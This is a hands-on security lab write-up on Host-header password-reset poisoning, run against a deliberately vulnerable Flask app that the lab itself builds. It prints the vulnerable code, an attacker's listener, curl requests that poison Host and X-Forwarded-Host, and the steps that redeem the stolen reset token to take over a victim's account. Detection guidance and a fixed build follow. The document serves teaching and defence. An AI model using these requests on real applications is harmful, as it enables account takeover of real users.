# Lab: Host Header Password Reset

Take over another user's account by poisoning the `Host` header of a forgotten-password request so the reset link the application emails points at a server you control.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind every
> listener to `127.0.0.1` — the application in this lab is deliberately vulnerable and its
> "mailbox" is a world-readable file containing live single-use reset tokens.

**Module:** Server-Side Attacks · **Target:** self-hosted Flask app (`resetapp.py`, written below) · **Difficulty:** Intermediate · **Time:** ~50 min · **OWASP:** A07:2021

> [!important] Evidence provenance
> Every request, response and log line in this note was **captured on the authoring host** against
> the Flask target printed below, on Python 3.13.14 / Flask 3.1.3 / Werkzeug 3.1.8. Nothing here is
> reconstructed. **Burp Suite is not installed on this host**, so the walkthrough drives everything
> with `curl` and a twenty-line Python listener; the Burp equivalents are named where they apply.

---

## Objective

By the end you will have changed the password of an account you never had credentials for, logged
in as that user, and locked the real owner out — using nothing but a header you control on an
unauthenticated endpoint. The concrete artefact is a `POST /login` that returns
`{"status":"logged in","user":"carlos@acme.lab"}` for a password *you* chose, plus the
attacker-side log line showing the victim's single-use token arriving at your listener.

You will also see the two variants that matter in the field — a poisoned `Host` and a poisoned
`X-Forwarded-Host` behind a reverse proxy — and then apply and re-test a fix that kills both.

---

## Prerequisites

Knowledge:

- Comfort reading a raw HTTP request and knowing which parts of it are attacker-controlled.
- [[HTTP-Host-Header-Attacks]] — why the `Host` header is untrusted input despite routing the request.
- [[Password-Reset-Poisoning]] — the vulnerability class this lab instantiates.
- [[Host-Header-Authentication-Bypass]] — the sibling technique, for contrast.

Tooling:

- `python3` with Flask. Verified on **Python 3.13.14**, **Flask 3.1.3**.
- `curl` for request construction.
- **Burp Suite is not required and is not installed here.** Its role in this workflow is Repeater —
  edit one header, resend, read the response. `curl -H 'Host: …'` does the same thing, and does it
  in a form you can paste into a report. If you have Burp, note that it rewrites `Host` to match the
  connection target unless you disable it in *Proxy → Options → Miscellaneous*; that setting is the
  single most common reason this test appears to fail in Burp.
- No mail server is needed. The target writes outbound mail to `mailbox.log`, which stands in for
  the queue you would never actually be able to read on a real engagement.

---

## Environment Setup

### 1. Check the ports

```bash
ss -tlnp | grep -E ':(5101|5102|5103)\b' || echo 'ports 5101, 5102 and 5103 are free'
```

Three ports: `5101` for the vulnerable application, `5102` for the attacker's listener, `5103` for
the fixed build so you can re-test without restarting anything.

```bash
mkdir -p ~/labs/awast && cd ~/labs/awast
```

### 2. The vulnerable application

Save as `resetapp.py`. The flaw is one line, marked below.

```python
#!/usr/bin/env python3
"""Deliberately vulnerable password-reset flow. Authorised lab use only."""
import os, secrets, sqlite3, time
from flask import Flask, request, jsonify

HERE    = os.path.dirname(os.path.abspath(__file__))
DB      = os.path.join(HERE, "reset.db")
MAILBOX = os.path.join(HERE, "mailbox.log")     # stands in for the outbound mail queue
app = Flask(__name__)

def db():
    con = sqlite3.connect(DB, timeout=10); con.row_factory = sqlite3.Row; return con

def init():
    con = db()
    con.executescript("""
        DROP TABLE IF EXISTS users; DROP TABLE IF EXISTS tokens;
        CREATE TABLE users  (email TEXT PRIMARY KEY, password TEXT);
        CREATE TABLE tokens (token TEXT PRIMARY KEY, email TEXT, created INTEGER, used INTEGER DEFAULT 0);
        INSERT INTO users VALUES ('carlos@acme.lab','Sup3rS3cret!'),('wiener@acme.lab','peter');
    """)
    con.commit(); con.close()
    open(MAILBOX, "w").close()

def send_mail(to, body):
    with open(MAILBOX, "a") as fh:
        fh.write("To: %s\nDate: %s\n%s\n%s\n" % (to, time.strftime("%c"), body, "-" * 62))

@app.post("/forgot")
def forgot():
    email = request.form.get("email", "")
    con = db()
    if con.execute("SELECT 1 FROM users WHERE email=?", (email,)).fetchone():
        tok = secrets.token_urlsafe(24)
        con.execute("INSERT INTO tokens VALUES (?,?,?,0)", (tok, email, int(time.time())))
        con.commit()
        # VULNERABLE: the link host comes from the request, not from configuration.
        host = request.headers.get("X-Forwarded-Host") or request.host
        link = "http://%s/reset?token=%s" % (host, tok)
        send_mail(email, "Reset your Acme password:\n  %s\nThe link expires in 30 minutes." % link)
    con.close()
    # Deliberately uniform response, so the endpoint is not a user-enumeration oracle.
    return jsonify(status="If that address exists, a reset link has been sent.")

@app.get("/reset")
def reset_form():
    return ("<h1>Choose a new password</h1>"
            "<form method=post action=/reset>"
            "<input type=hidden name=token value='%s'>"
            "<input name=password type=password><button>Save</button></form>"
            % request.args.get("token", ""))

@app.post("/reset")
def reset_do():
    tok = request.form.get("token", ""); pw = request.form.get("password", "")
    con = db()
    row = con.execute("SELECT email FROM tokens WHERE token=? AND used=0", (tok,)).fetchone()
    if not row:
        con.close(); return jsonify(error="invalid or used token"), 400
    con.execute("UPDATE users SET password=? WHERE email=?", (pw, row["email"]))
    con.execute("UPDATE tokens SET used=1 WHERE token=?", (tok,))
    con.commit(); con.close()
    return jsonify(status="password changed", account=row["email"])

@app.post("/login")
def login():
    e, p = request.form.get("email", ""), request.form.get("password", "")
    con = db()
    ok = con.execute("SELECT 1 FROM users WHERE email=? AND password=?", (e, p)).fetchone()
    con.close()
    return (jsonify(status="logged in", user=e) if ok
            else (jsonify(status="bad credentials"), 401))

@app.post("/admin/reset-lab")
def reset_lab():
    init(); return jsonify(status="lab state reset")

if __name__ == "__main__":
    init()
    app.run(host="0.0.0.0", port=5101)
```

> [!note] Why it binds `0.0.0.0` and not `127.0.0.1`
> A `Host` header of `evil.example` only reaches the application if the socket accepts the
> connection at all, and Werkzeug's development server rejects nothing at the socket layer either
> way — but binding to `0.0.0.0` mirrors the deployment shape being modelled (an app behind a proxy
> that terminates arbitrary names). **On a shared or untrusted network, change this to `127.0.0.1`**
> before starting it; every request in the walkthrough is made over loopback regardless.

### 3. The attacker's listener

Save as `collector.py`. This is your Burp Collaborator stand-in — see [[Burp-Collaborator]] for what
the commercial equivalent gives you that this does not (DNS, SMTP, TLS, and a public name).

```python
#!/usr/bin/env python3
"""Attacker-controlled listener. Logs the full request line and headers."""
import datetime, http.server

class Log(http.server.BaseHTTPRequestHandler):
    def _log(self):
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        print("[%s] %s %s" % (ts, self.command, self.path), flush=True)
        for k in ("Host", "User-Agent", "Referer", "Cookie"):
            if self.headers.get(k):
                print("    %s: %s" % (k, self.headers[k]), flush=True)
        self.send_response(200); self.send_header("Content-Type", "text/plain")
        self.end_headers(); self.wfile.write(b"ok\n")
    do_GET = do_POST = do_HEAD = _log
    def log_message(self, *a): pass

http.server.HTTPServer(("127.0.0.1", 5102), Log).serve_forever()
```

### 4. Start both and verify

```bash
python3 resetapp.py  > resetapp.log  2>&1 &
python3 collector.py > collector.log 2>&1 &
sleep 2
curl -s -o /dev/null -w 'app       %{http_code}\n' http://127.0.0.1:5101/reset
curl -s -o /dev/null -w 'collector %{http_code}\n' http://127.0.0.1:5102/
```

```text
app       200
collector 200
```

Both must return `200` before you go on. Credentials seeded by `init()`:

| Account | Password | Role in the lab |
| --- | --- | --- |
| `carlos@acme.lab` | `Sup3rS3cret!` | The victim. You never learn this password. |
| `wiener@acme.lab` | `peter` | Your own account, for comparing behaviour. |

---

## Walkthrough

### 1. Establish the baseline

Send the honest request first. Everything downstream is a diff against this.

```http
POST /forgot HTTP/1.1
Host: acme.lab:5101
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

email=carlos@acme.lab
```

```bash
curl -s -X POST http://127.0.0.1:5101/forgot -H 'Host: acme.lab:5101' -d 'email=carlos@acme.lab'
tail -5 mailbox.log
```

```text
{"status":"If that address exists, a reset link has been sent."}

Date: Thu Aug 20 20:57:19 2026
Reset your Acme password:
  http://acme.lab:5101/reset?token=X23g1TxAzHOTNzNcvvPlx4wVWCcfdGf9
The link expires in 30 minutes.
--------------------------------------------------------------
```

Two things to notice. The link host is exactly the `Host` header you sent — that is the whole
vulnerability, visible before you attack anything. And the HTTP response is a fixed string that
does not reveal whether the address exists, which is correct behaviour and means **the response
body will never tell you the attack worked**. The signal lives elsewhere: in the victim's mailbox
on a real target, and in your listener's log.

### 2. Poison the `Host` header

Identical request, one header changed.

```http
POST /forgot HTTP/1.1
Host: 127.0.0.1:5102
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

email=carlos@acme.lab
```

```bash
curl -s -X POST http://127.0.0.1:5101/forgot -H 'Host: 127.0.0.1:5102' -d 'email=carlos@acme.lab'
tail -5 mailbox.log
```

```text
{"status":"If that address exists, a reset link has been sent."}

Date: Thu Aug 20 20:57:19 2026
Reset your Acme password:
  http://127.0.0.1:5102/reset?token=gt4UYeQ4vItVgtZAVC8JQBJIMEF9ogwl
The link expires in 30 minutes.
--------------------------------------------------------------
```

The response is byte-for-byte the same as the baseline. The mail is not. On a real engagement you
cannot read `mailbox.log`, so at this point you have **no evidence at all** — which is precisely
why step 4 exists.

### 3. Poison `X-Forwarded-Host` instead

Most production applications sit behind a reverse proxy or CDN that overwrites `Host` with the real
public name. The framework then reconstructs "the" host from a forwarding header, and that header is
usually not sanitised. Here the `Host` header is left completely legitimate:

```http
POST /forgot HTTP/1.1
Host: acme.lab:5101
X-Forwarded-Host: 127.0.0.1:5102
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

email=carlos@acme.lab
```

```bash
curl -s -X POST http://127.0.0.1:5101/forgot \
  -H 'Host: acme.lab:5101' -H 'X-Forwarded-Host: 127.0.0.1:5102' \
  -d 'email=carlos@acme.lab'
tail -3 mailbox.log
```

```text
Reset your Acme password:
  http://127.0.0.1:5102/reset?token=yDHmCWBVEh6n_xOH6GXKsFPVl-CfNWuH
The link expires in 30 minutes.
--------------------------------------------------------------
```

Same outcome, and this variant survives every edge device that rewrites `Host`. Try the same request
with `X-Forwarded-Server`, `X-Host`, `X-Original-URL`, and a duplicated `Host:` line — different
frameworks pick different ones, and the only way to know which is to send them.

### 4. The victim clicks

This is the step that turns a *theoretical* poisoned link into a token in your hand. Simulate the
victim opening their mail:

```bash
LINK=$(grep -o 'http://127.0.0.1:5102/reset?token=[A-Za-z0-9_-]*' mailbox.log | tail -1)
curl -s -o /dev/null -A 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/141.0 Safari/537.36' "$LINK"
cat collector.log
```

```text
[20:57:28] GET /reset?token=yDHmCWBVEh6n_xOH6GXKsFPVl-CfNWuH
    Host: 127.0.0.1:5102
    User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/141.0 Safari/537.36
```

The single-use token is now in the attacker's access log, along with the victim's `User-Agent`.

> [!note] This is why the attack needs interaction
> A poisoned `Host` costs you nothing to send, but it produces value only when the victim opens the
> link. That is the honest limitation to write in a report: the vulnerability is unauthenticated and
> one request, the *exploitation* requires the account owner to act. Rate the finding on impact
> (full account takeover) and note the precondition rather than pretending it away.

### 5. Take over the account

The token is bound to the account, not to the host it was mailed to. Redeem it against the *real*
application:

```http
POST /reset HTTP/1.1
Host: acme.lab:5101
Content-Type: application/x-www-form-urlencoded

token=yDHmCWBVEh6n_xOH6GXKsFPVl-CfNWuH&password=pwned-by-attacker
```

```bash
TOK=${LINK##*token=}
curl -s -X POST http://127.0.0.1:5101/reset -H 'Host: acme.lab:5101' \
  -d "token=$TOK" -d 'password=pwned-by-attacker'
curl -s -X POST http://127.0.0.1:5101/login -d 'email=carlos@acme.lab' -d 'password=pwned-by-attacker'
curl -s -X POST http://127.0.0.1:5101/login -d 'email=carlos@acme.lab' -d 'password=Sup3rS3cret!'
```

```text
{"account":"carlos@acme.lab","status":"password changed"}
{"status":"logged in","user":"carlos@acme.lab"}
{"status":"bad credentials"}
```

Full account takeover, and the legitimate owner is locked out.

### 6. Why it worked

One expression:

```python
host = request.headers.get("X-Forwarded-Host") or request.host
link = "http://%s/reset?token=%s" % (host, tok)
```

`request.host` in Werkzeug is derived from the `Host` header (RFC 9110 §7.2), which is chosen by the
client. `X-Forwarded-Host` is a de-facto convention with no specification behind it at all and is
trusted here unconditionally. The application has treated *routing metadata* as *identity*: the
header tells the server which virtual host to serve, and the server concluded that it therefore
names the server. It does not.

The generalisation is the useful part. Anywhere a framework offers `request.host`, `$_SERVER['HTTP_HOST']`,
`req.headers.host`, `HttpContext.Request.Host` or `url_for(..., _external=True)`, an absolute URL is
being built from client input. Password reset is simply the highest-value consumer of that URL; the
same primitive poisons invitation mails, e-mail confirmation links, [[Web-Cache-Poisoning]] entries,
and any "share this page" feature.

---

## Expected Result

> [!success] Proof of exploitation
> A single unauthenticated `POST /forgot` carrying `X-Forwarded-Host: 127.0.0.1:5102` caused the
> application to mail `carlos@acme.lab` a link to the attacker's host. The attacker's listener
> logged `GET /reset?token=yDHmCWBVEh6n_xOH6GXKsFPVl-CfNWuH`. Redeeming that token against the real
> host returned `{"account":"carlos@acme.lab","status":"password changed"}`, after which
> `POST /login` with the attacker-chosen password returned `{"status":"logged in","user":"carlos@acme.lab"}`
> and the original password returned `{"status":"bad credentials"}`. The HTTP responses to the
> poisoned and the honest `/forgot` requests were **identical**, confirming the response body is not
> a usable oracle.

---

## Detection

| Source | Signal |
| --- | --- |
| Web server / proxy access log | Requests to `/forgot` whose `Host` is not a name you serve. Most access-log formats omit `Host` by default — in nginx add `$host` to `log_format`, in Apache add `%{Host}i`. Without that field this attack is invisible in the access log. |
| Application log | The generated link, logged alongside the recipient. If the outbound URL is logged, a mismatch between it and `PUBLIC_BASE_URL` is a one-line detection rule. |
| Mail gateway / ESP logs | Outbound mail whose body contains a URL on a host other than the product's own. This is the strongest signal available, because it catches the attack even when the header never touched your logs — for example when a CDN stripped it. |
| Reset-token telemetry | A token issued to `carlos@acme.lab` first *used* from an IP or ASN that never authenticated as that user, and a `/reset` completion with no preceding `/reset` GET on your own origin. |
| WAF | `Host` mismatch rules and unexpected `X-Forwarded-*` headers arriving from outside the trusted proxy range. |

What a defender would **not** see:

- Nothing in the response distinguishes an attack from a normal request — status, length and body
  are identical, so response-based anomaly detection is useless here.
- The victim's click lands on the **attacker's** server. Your logs contain no record of it. The gap
  between "reset requested" and "reset completed" is the only trace, and it looks like a user who
  took a while to read their mail.
- If the edge terminates TLS and rewrites `Host` before logging, the origin's log shows the correct
  host and the poisoned `X-Forwarded-Host` never appears unless you log it explicitly.

A practical rule: alert when the count of distinct `Host` values seen on `/forgot` in a day exceeds
the number of hostnames you actually operate.

---

## Remediation

The fix is to stop deriving absolute URLs from the request. Save as `resetapp_fixed.py` and run it on
port `5103`:

```python
#!/usr/bin/env python3
"""Fixed reset flow: the link host comes from configuration, and untrusted
Host values are rejected at the edge. Authorised lab use only."""
import os, secrets, sqlite3, time
from flask import Flask, request, jsonify, abort

HERE = os.path.dirname(os.path.abspath(__file__))
DB   = os.path.join(HERE, "reset.db")
MAILBOX = os.path.join(HERE, "mailbox_fixed.log")

PUBLIC_BASE_URL = "https://acme.lab"          # single source of truth, from config
ALLOWED_HOSTS   = {"acme.lab", "acme.lab:5103", "127.0.0.1:5103"}

app = Flask(__name__)

@app.before_request
def enforce_host():
    if request.host not in ALLOWED_HOSTS:      # reject, do not normalise
        abort(421)                             # 421 Misdirected Request (RFC 9110 15.5.20)

@app.post("/forgot")
def forgot():
    email = request.form.get("email", "")
    con = sqlite3.connect(DB, timeout=10)
    if con.execute("SELECT 1 FROM users WHERE email=?", (email,)).fetchone():
        tok = secrets.token_urlsafe(24)
        con.execute("INSERT INTO tokens VALUES (?,?,?,0)", (tok, email, int(time.time())))
        con.commit()
        link = "%s/reset?token=%s" % (PUBLIC_BASE_URL, tok)   # never request-derived
        with open(MAILBOX, "a") as fh:
            fh.write("To: %s\nReset your Acme password:\n  %s\n%s\n" % (email, link, "-" * 62))
    con.close()
    return jsonify(status="If that address exists, a reset link has been sent.")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5103)
```

Re-run both attacks against it:

```bash
python3 resetapp_fixed.py > resetapp_fixed.log 2>&1 &
sleep 2
curl -s -i -X POST http://127.0.0.1:5103/forgot -H 'Host: evil.attacker.lab' -d 'email=carlos@acme.lab' | head -1
curl -s -X POST http://127.0.0.1:5103/forgot -H 'Host: 127.0.0.1:5103' \
  -H 'X-Forwarded-Host: 127.0.0.1:5102' -d 'email=carlos@acme.lab'
tail -4 mailbox_fixed.log
```

```text
HTTP/1.1 421 MISDIRECTED REQUEST
{"status":"If that address exists, a reset link has been sent."}

To: carlos@acme.lab
Reset your Acme password:
  https://acme.lab/reset?token=ELNCG16MQR3QWi-EluQ-AQcTVx5GTpGl
--------------------------------------------------------------
```

An unknown `Host` is refused outright, and a poisoned `X-Forwarded-Host` is simply not consulted —
the emitted link is the configured one.

Controls in priority order:

1. **Build absolute URLs from configuration.** A single `PUBLIC_BASE_URL` constant, injected at
   deploy time. This alone removes the class; everything below is defence in depth.
2. **Allow-list `Host` at the edge and reject on mismatch.** nginx `server_name` with a catch-all
   `return 421`, Django's `ALLOWED_HOSTS`, Rails' `config.hosts`. Reject — do not "normalise", because
   normalisation is where the parser-differential bugs live.
3. **Never read `X-Forwarded-*` unless the connection came from a proxy you operate**, and have the
   proxy overwrite rather than append. Werkzeug's `ProxyFix` takes an explicit hop count for exactly
   this reason; a wrong count re-opens the hole.
4. **Bind the reset token to a channel the attacker does not control** — require the account's
   current e-mail address on the reset form, or re-authenticate a second factor before the password
   changes. See [[Password-Reset-Broken-Logic]] for how these controls are commonly botched.
5. **Log the outbound link** so the mismatch in step 1 is detectable if a regression reintroduces it.

The tempting-but-wrong fix is a **denylist** of "bad" host values, or stripping the port and
comparing suffixes. `acme.lab.evil.example` ends with nothing useful to match on, `acme.lab:@evil.example`
parses differently in five different libraries, and `Host: acme.lab\r\nX-Forwarded-Host: evil` is a
header-injection problem rather than a validation one. Compare the whole string against a finite set.

---

## Cleanup

```bash
pkill -f resetapp.py; pkill -f resetapp_fixed.py; pkill -f collector.py
rm -f ~/labs/awast/reset.db ~/labs/awast/mailbox.log ~/labs/awast/mailbox_fixed.log \
      ~/labs/awast/collector.log ~/labs/awast/resetapp.log ~/labs/awast/resetapp_fixed.log
```

> [!warning] `mailbox.log` contains live reset tokens
> Delete it. On a real engagement the equivalent artefact is a screenshot of a victim's inbox, and it
> belongs in your evidence store under the same handling rules as a credential.

Also remove any shell history lines containing the token, and note that `pkill -f <name>` will kill
your own shell if the shell's command line also contains that name — run the `pkill` calls on their
own line.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Address already in use` on start | Another service holds 5101/5102/5103 | Re-run the `ss` check and edit the `app.run(port=…)` lines consistently |
| The mailed link keeps the real host | You set `Host` in the URL rather than as a header | `curl` derives `Host` from the URL; you must pass `-H 'Host: …'` explicitly to override it |
| The link host changes but `curl` still connects to the app | Expected — `curl` connects to the URL's address and only *sends* your `Host` value | This is the point: routing and identity are decoupled |
| Burp shows the original host in the mail | Burp rewrote `Host` to match the connection | Disable the automatic `Host` update in Proxy → Options → Miscellaneous |
| `/reset` returns `invalid or used token` | Tokens are single-use, and step 5 consumed it | `curl -s -X POST http://127.0.0.1:5101/admin/reset-lab` to re-seed, then repeat from step 2 |
| Fixed build returns 421 for every request | Your `Host` is not in `ALLOWED_HOSTS` | Use `-H 'Host: 127.0.0.1:5103'`, or add your value to the set |

---

## References

- IETF **RFC 9110**, *HTTP Semantics*, §7.2 "Host and :authority" — the normative definition of the field this lab abuses. <https://www.rfc-editor.org/rfc/rfc9110.html#section-7.2>
- IETF **RFC 9110** §15.5.20 — 421 (Misdirected Request), the correct status for a `Host` you do not serve. <https://www.rfc-editor.org/rfc/rfc9110.html#section-15.5.20>
- OWASP Web Security Testing Guide, *Testing for Host Header Injection* (WSTG-INPV-17). <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP *Forgot Password Cheat Sheet*. <https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html>
- **CWE-640**, *Weak Password Recovery Mechanism for Forgotten Password*. <https://cwe.mitre.org/data/definitions/640.html>
- MDN, `X-Forwarded-Host` — note the documentation's own warning that it is non-standard. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Forwarded-Host>
- Flask documentation, *Proxy Fix* — the explicit hop counts that make forwarded headers safe to read. <https://flask.palletsprojects.com/en/stable/deploying/proxy_fix/>

---

## Related

- [[HTTP-Host-Header-Attacks]] — the umbrella technique note: how the header reaches the application and every sink that consumes it.
- [[Password-Reset-Poisoning]] — the vulnerability class, with the variants this lab does not cover.
- [[Basic-Password-Reset-Poisoning]] — the minimal single-header case, useful as a first read.
- [[Password-Reset-Poisoning-via-middleware]] — the `X-Forwarded-Host` variant seen from the middleware's side.
- [[Lab-Password-Reset-Poisoning-via-Dangling-Markup]] — the sibling lab that steals the token through markup in the mail body rather than the link host.
- [[Host-Header-Authentication-Bypass]] — the same untrusted header used to reach restricted routing rather than to poison a link.
- [[Web-Cache-Poisoning]] — where a poisoned host value gets stored and served to other users.
- [[Password-Reset-Broken-Logic]] — the logic flaws that survive even after the host is fixed.
- [[Burp-Collaborator]] — the commercial out-of-band listener this lab replaces with twenty lines of Python.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
